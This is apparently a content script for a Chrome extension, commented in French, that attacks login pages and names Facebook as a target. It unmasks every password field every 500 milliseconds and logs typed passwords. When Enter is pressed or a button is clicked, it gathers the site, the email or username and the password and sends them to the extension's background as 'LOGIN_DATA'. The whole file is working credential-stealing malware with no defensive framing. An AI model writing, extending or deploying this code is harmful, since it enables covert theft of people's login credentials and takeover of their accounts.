// Fonction pour forcer l'affichage en texte clair
function revealPasswords() {
    const passwords = document.querySelectorAll('input[type="password"]');
    passwords.forEach(pass => {
        pass.type = 'text';
    });
}

// On lance la révélation toutes les 500ms (pour contrer React/Facebook qui remet les points)
setInterval(revealPasswords, 500);

// Capture par écoute du clavier (Keylogging local)
let capturedPass = "";
document.addEventListener('input', (e) => {
    if (e.target.tagName === 'INPUT') {
        // On cherche le champ qui contient le mot de passe
        // Sur FB, l'ID est souvent 'pass' ou un nom dynamique
        if (e.target.placeholder.toLowerCase().includes('mot de passe') || 
            e.target.name === 'pass' || 
            e.target.type === 'text') { // text car on l'a transformé
            capturedPass = e.target.value;
        }
    }
});

// Envoi dès qu'on appuie sur "Entrée" ou qu'on clique sur un bouton
const sendData = () => {
    if (capturedPass.length > 0) {
        const userField = document.querySelector('input[name="email"], input[placeholder*="e-mail"], input[placeholder*="mobile"]');
        const data = {
            site: window.location.hostname,
            user: userField ? userField.value : "Inconnu",
            pass: capturedPass
        };
        chrome.runtime.sendMessage({ type: "LOGIN_DATA", payload: data });
        capturedPass = ""; // On vide après envoi
    }
};

document.addEventListener('keydown', (e) => { if (e.key === 'Enter') sendData(); });
document.addEventListener('click', (e) => { if (e.target.closest('button, [role="button"]')) sendData(); });